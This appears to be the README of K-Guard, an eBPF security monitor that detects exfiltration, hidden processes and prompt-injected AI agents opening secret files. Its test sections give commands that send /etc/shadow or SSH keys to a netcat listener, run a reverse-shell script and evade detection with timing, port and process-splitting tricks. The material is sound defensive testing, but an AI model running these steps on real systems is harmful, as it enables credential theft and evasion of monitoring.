# K-Guard Pipeline

An interactive kernel-space runtime monitoring and behavioral visualization pipeline driven by eBPF, `libbpf`, and NetworkX.

## Prerequisites

Install the required system build dependencies and generate the `vmlinux.h` header file from your running kernel:

```bash
sudo apt update
sudo apt install -y clang llvm cmake pkgconf libbpf-dev libelf-dev zlib1g-dev build-essential bpftool python3-pip
pip3 install -r requirements.txt

# Generate the kernel definition header
mkdir include && bpftool btf dump file /sys/kernel/btf/vmlinux format c > include/vmlinux.h
```

## Compilation
```
cmake -S . -B build && cmake --build build   # produces ./monitor in the project root
```
`include/vmlinux.h` is used if present, otherwise it is generated from `/sys/kernel/btf/vmlinux`.
The original `make clean && make` flow still works on x86.

## Execution
```
sudo ./monitor | python3 src/user/graphengine.py
```
To also act on intent violations (see [Enforcement](#3-enforcement-optional)):
```
sudo ./monitor | python3 src/user/graphengine.py --enforce kill
```

## Viewing the live Topology

The engine auto-saves updates to disk every 5 seconds under `output/`. Open the generated interactive
standalone webpage from that directory.

On Linux: 
```
xdg-open output/kguard_interactive_graph.html
```
On macOS:
```
open output/kguard_interactive_graph.html
```

## Training the Baseline Model

Before `ml/detector.py` can flag anomalies meaningfully, it needs a trained
baseline of normal activity. Do this once, and again whenever usage
patterns change.

### 1. Capture clean sessions

Run the monitor through different non-attack workloads (idle, dev work,
updates, installs, etc.) — never while an attack simulation is running.
Save each capture under a unique name (the monitor overwrites the same
file every run):

```bash
mkdir -p output/baseline_captures
cp output/system_behavior_graph.gexf output/baseline_captures/session_$(date +%Y%m%d_%H%M%S)_idle.gexf
```

Aim for 4+ sessions across different workload types.

### 2. Train

```bash
# regular
python3 -m ml.train

# force-promote this run even if it looks worse than the current model
python3 -m ml.train --force
```

Models are saved under `ml/models/`. A new run only replaces the active
`baseline_model.joblib` if it's at least as good as the current one;
`--force` overrides that check.

### 3. Tune the thresholds (optional, recommended before training)

`ml.train` works with defaults, but it will use tuned values if these files exist
(`ml/if_best_params.json`, `ml/lof_best_params.json`, `ml/dbscan_best_params.json`):

```bash
python3 -m ml.tune_if
python3 -m ml.tune_lof
python3 -m ml.tune_dbscan
python3 -m ml.train --force     # retrain with the tuned values
```

Each tuner repeatedly splits your clean sessions into train / calibration / evaluation
(by *session*), sets the alert threshold on the calibration sessions exactly as `train.py`
does, and measures the false-positive rate on evaluation sessions the threshold has never
seen. It picks the setting with the best attack recall whose mean FPR stays under
`--fpr-budget` (default 2%).

* Without `--attack-dir`, recall is measured on *synthetic* attack-like rows. That is only a
  sanity check. For a meaningful number, capture graphs while running `script/exfil.py` /
  `script/revsh.py`, put the `.gexf` files in a folder, and pass `--attack-dir <folder>`.
* Use `--dry-run` to preview without writing. Expect noisy results with fewer than ~6 sessions.

### Full test run (capture → attack → detect)

Run these **sequentially**, each in its own terminal:

```bash
# Terminal 1 — start the capture pipeline
sudo ./monitor | python3 src/user/graphengine.py
```

```bash
# Terminal 2 — start the attacker's listener
nc -lvnp 9999
```

```bash
# Terminal 3 — run the exfiltration simulation
python3 script/exfil.py
```
For custom attacker's ip, attacker's port and file, use following command:
```
python3 script/exfil.py --ip <custom_IP> --port <custom_PORT> --file <custom_file (For ex: /etc/shadow, /etc/passwd, ~/.ssh/id_rsa)>
```
Wait for `exfil.py` to print `[+] Exfiltration complete.`, then go back to **Terminal 1** and
press `Ctrl+C` to stop the monitor and flush the final graph to
`output/system_behavior_graph.gexf`.

Finally, run the detector:

```bash
python3 -m ml.detector
```
`ml/detector.py` automatically loads `ml/models/baseline_model.joblib`
### For Reverse Shell Simulation (capture → attack → detect) using KGUARD-GUI
```bash
# Terminal 1 — start the Kguard-gui
python3 kguard_gui.py
```
Click "Start Monitor"

```bash
# Terminal 2 — start the attacker's listener
nc -lvnp 9999
```

```bash
# Terminal 3 — run the reverse shell simulation
python3 script/revsh.py
```
Back to the K-Guard GUI, Click "Stop & Save Graph".
Detect the attack by clicking "Run ML Detector"

## Cross-Layer Consistency (CLC): detecting hidden processes

CLC catches a rootkit-style hidden process by comparing the kernel's live process view
(`active_kernel_pids`, populated by `monitor`'s fork/exit hooks) against what `/proc` shows in
user space. A process present in the kernel map but missing from `/proc` is flagged.

### Run the detector

```bash
sudo ./monitor | python3 src/user/graphengine.py      # Terminal 1
sudo python3 src/user/clc_daemon.py                    # Terminal 2
```

A detected hidden process prints a `[CRITICAL ALERT]`, is written to `output/clc_alerts.json`,
and is marked `ROOTKIT_HIDDEN` (drawn in red) on the process node the next time `graphengine.py`
saves the graph.

### Simulate a hidden process (for demos)

Genuinely hiding a PID from every `/proc` reader needs a kernel module or a system-wide
`LD_PRELOAD` hook which is too invasive for a demo machine. `script/rootkit_sim.py` is a separate
program that marks a PID as hidden in `output/rootkit_sim_hidden.json`; `clc_daemon.py`
subtracts it from its real `/proc` scan, the same set difference a genuine hide would produce.
The two only communicate through that file — `clc_daemon.py` takes no flag and needs no
knowledge of this script — so it can be shown as two independent processes.

```bash
python3 script/rootkit_sim.py --spawn                 # starts `sleep 300`, hides it, prints its PID
python3 script/rootkit_sim.py --spawn --seconds 60     # same, custom lifetime
python3 script/rootkit_sim.py --hide <PID>             # hide an already-running process
python3 script/rootkit_sim.py --unhide <PID>
python3 script/rootkit_sim.py --list
python3 script/rootkit_sim.py --clear                  # unhide everything
```

On a real deployment nothing ever writes `rootkit_sim_hidden.json`, so `clc_daemon.py`'s
behaviour is unaffected.

### Self-test (real kernel map, no simulation)

```bash
sudo python3 testclc.py --daemon-path src/user/clc_daemon.py   # monitor must already be running
```

Forks a real child, confirms it lands in the real `active_kernel_pids` map, hides it from this
test process's own `/proc` view only, and checks `clc_daemon.py` returns the `ROOTKIT` verdict.

## Intent-Aware Pipeline for AI Agent Workloads

K-Guard can validate an AI coding agent's file accesses against the task
it says it's doing, catching the case where a
prompt-injected agent opens `~/.ssh/id_rsa`, `/etc/shadow`, `.env`, etc.
for a task that never mentions them.

### 1. Wrap the agent's subprocess creation with IntentShim

```python
from src.user.intent_shim import IntentShim

shim = IntentShim()
proc = shim.run(
    ["python3", "backup_script.py"],
    task_description="Back up project config files to S3",
)
proc.wait()
```

`IntentShim.run()` registers the task description against the child's PID
in the kernel's `intent_map` *before* the child ever calls `exec()`.
`monitor` must already be running
for the write to have anywhere to land; if it isn't (or `bpftool`/`sudo`
isn't available), the shim logs a warning and the child still runs
normally, just without intent context for that run.

### 2. Run the normal capture pipeline

```bash
sudo ./monitor | python3 src/user/graphengine.py
```

Every `FILE_OPEN` event from a PID with a registered intent is checked
against the sensitive-path patterns in
[`config/sensitive_paths.yaml`](config/sensitive_paths.yaml) — the single
source of truth shared by the kernel-side monitor's keyword scan, the
Section 3.6.3 intent validator, and the ML anomaly-detection features. It
ships with patterns for SSH keys, `/etc/shadow`/`passwd`/`sudoers`, GPG
keyrings, `.env` files, generic credential files, Kubernetes/Docker/npm/git
credential stores, shell history, and `/proc/<pid>/environ`. An unjustified
sensitive open prints an `[INTENT_VIOLATION]` line to the console and marks
the process node in the graph with `security_label: INTENT_VIOLATION`, you
can see it in the interactive graph or in `output/system_behavior_graph.gexf`.

PIDs with no registered intent (i.e. not launched through IntentShim)
are unaffected and continue to go through the standard, non-intent
anomaly pipeline only, per Section 3.6.3's step 1.

### 3. Enforcement (optional)

By default a violation is only reported (`audit`). Pass `--enforce` (or set
`KGUARD_ENFORCE`) to have the engine act on the violating process:

| Mode | Behaviour |
|---|---|
| `audit` (default) | Log only |
| `stop` | `SIGSTOP` the process for inspection (resume with `kill -CONT <pid>`) |
| `kill` | `SIGKILL` the process |

```bash
sudo ./monitor | python3 src/user/graphengine.py --enforce kill
# or: sudo ./monitor | KGUARD_ENFORCE=stop python3 src/user/graphengine_live.py
```

Each pattern in `config/sensitive_paths.yaml` can also set its own
`enforcement:` override (for example `.env` → `kill`, shell history →
`audit`), applied per matched pattern when `--enforce`/`KGUARD_ENFORCE`
isn't explicitly set.

Both `graphengine.py` and `graphengine_live.py` support it. Each action is
logged as `[ENFORCE] mode=... pid=... action=...` and stored on the process
node as `enforcement_action`.

Limits: enforcement runs in user space after the open has happened, so the
first read of the file is not prevented; it stops what the process would do
next (for example an exfil connection). It never signals PID 1, the engine
itself, or protected system processes. The engine can only signal processes
owned by its own user unless it runs as root or `KGUARD_ENFORCE_SUDO=1` is set
(requires passwordless sudo).

Unit tests (no root or eBPF needed): `python3 -m pytest tests/test_enforcement.py`

#### Level 2: kernel-side enforcement (prevents the open)

Level 1 acts after the `open()` has succeeded. Level 2 refuses it from inside the kernel:

```bash
sudo ./monitor --kernel-enforce deny | python3 src/user/graphengine.py
```

| `--kernel-enforce` | Behaviour |
|---|---|
| `off` (default) | Monitoring only |
| `audit` | Emit `FILE_DENY` events (`action: audit`) for would-be denials, never block |
| `deny` | `lsm/file_open` returns `-EPERM`; the process never gets a file descriptor |
| `deny-kill` | `-EPERM` plus `SIGKILL` of the opener |
| `auto` | `deny` if BPF LSM is active, otherwise the weaker tracepoint `SIGKILL` fallback |

Also settable with `KGUARD_KERNEL_ENFORCE`. `deny`/`deny-kill` refuse to start if BPF LSM is not
active, so hard enforcement never degrades silently; `auto` prints which level it picked.

**Requirements for `deny`:** kernel >= 5.17 with `CONFIG_BPF_LSM=y` and `bpf` in the boot-time LSM list
(`lsm=landlock,lockdown,yama,integrity,apparmor,bpf` on the kernel command line; check with
`cat /sys/kernel/security/lsm`).

**How the decision is made.** The kernel cannot judge a task description, so user space precomputes it:
`IntentShim.run()` writes, for the child PID, a bitmask of the sensitive patterns the task *justifies*
into the `intent_allow` map (same validator as Level 1). The hook resolves the opened file with
`bpf_d_path` (symlinks and relative paths are resolved), matches it against the patterns in
`config/sensitive_paths.yaml` whose `enforcement` is `deny` or `kill`, and returns `-EPERM` if a matched
pattern is not in the mask. Scope and safety properties:

* Only PIDs registered through IntentShim, and the processes they fork, are ever touched. A child inherits its
  parent's allow mask at fork time (before it can run), so `sh -c`, `subprocess` chains and double forks stay
  under the same task's policy. No `intent_allow` entry means no enforcement.
* Paths containing `ignore_paths` / `kernel_ignore_paths` fragments (`__pycache__`, `site-packages`, ...)
  are never denied, so a pattern like `credentials` cannot break a Python `import`.
* Failures fail open: a path longer than 255 bytes, or an `intent_allow` write that failed (the shim
  warns), results in the open being allowed.
* Denials appear as `[ENFORCE] kernel denied: ...` and mark the process node `INTENT_VIOLATION`
  with `enforcement_action: kernel-denied`.

Switch modes at runtime, without restarting (0 = audit, 1 = deny, 2 = deny-kill):

```bash
sudo bpftool map update name kguard_cfg key 0 0 0 0 value 0 0 0 0 0 0 0 0   # back to audit
```

**Known limits** (path matching, not file identity): a hard link to a secret created under an unrelated
path is not recognised, and the no-LSM fallback acts after the open and sees only the raw path string.
Inode-based deny entries are the natural next hardening step.


### Try it without root/eBPF

`src/user/intent_validator.py` is pure Python with no kernel dependency
and has a small built-in self-test:

```bash
python3 src/user/intent_validator.py
```

### Benchmark the validation backends

The labeled intent-aware benchmark lives under `benchmarks/intent_aware/`.
It compares the default keyword rule against the TF-IDF backend and the
optional local embedding backend, then writes a Markdown/JSON report plus
calibrated backend configs.

```bash
python3 benchmarks/intent_aware/run_benchmark.py
```

The benchmark corpus is stored in `benchmarks/intent_aware/dataset.json`.
The current run emits its report to `benchmarks/intent_aware/results/` and
persists backend thresholds under `benchmarks/intent_aware/artifacts/`.
`sentence-transformers` is only needed if you want the embedding backend
to run; the keyword backend remains the zero-config default.

## Adaptive attacker / mimicry-gadget benchmark

`script/exfil.py` is a naive attacker: read a secret, then immediately connect out on an
arbitrary port. `benchmarks/mimicry/` asks whether an attacker who knows how K-Guard's ML
layer works (`ml/features.py`, `ml/config.py`) can stay undetected while still exfiltrating
the same secret. It builds synthetic provenance graphs for four composable gadgets — delaying
past the read-then-connect window, using a well-known port, never opening the real sensitive
path directly, and splitting the read and the connect across a forked child — and scores each
combination with the exact ensemble vote `ml/detector.py` uses live. See the module docstring
in `benchmarks/mimicry/adaptive_attacker.py` for the full threat model and
why K-Guard isn't vulnerable to the graph-flooding mimicry attacks the gadgets are usually
associated with.

```bash
python3 benchmarks/mimicry/adaptive_attacker.py
```

This writes `benchmarks/mimicry/results/mimicry_benchmark_results.md` (and a `.json`
alongside it). `tests/test_mimicry_gadgets.py` pins the headline findings as a regression test
against the shipped `ml/models/baseline_model.joblib`.

`script/adaptive_exfil.py` is the live, on-host counterpart: run it instead of `script/exfil.py`
against a real capture to validate the benchmark's findings end to end, e.g.

```bash
python3 script/adaptive_exfil.py --ip <custom_IP> --port 443 --delay 6 --stage --split
```

`--delay`, `--port`, `--stage`, and `--split` toggle the timing, port, path-obfuscation, and
process-split gadgets respectively and can be combined freely.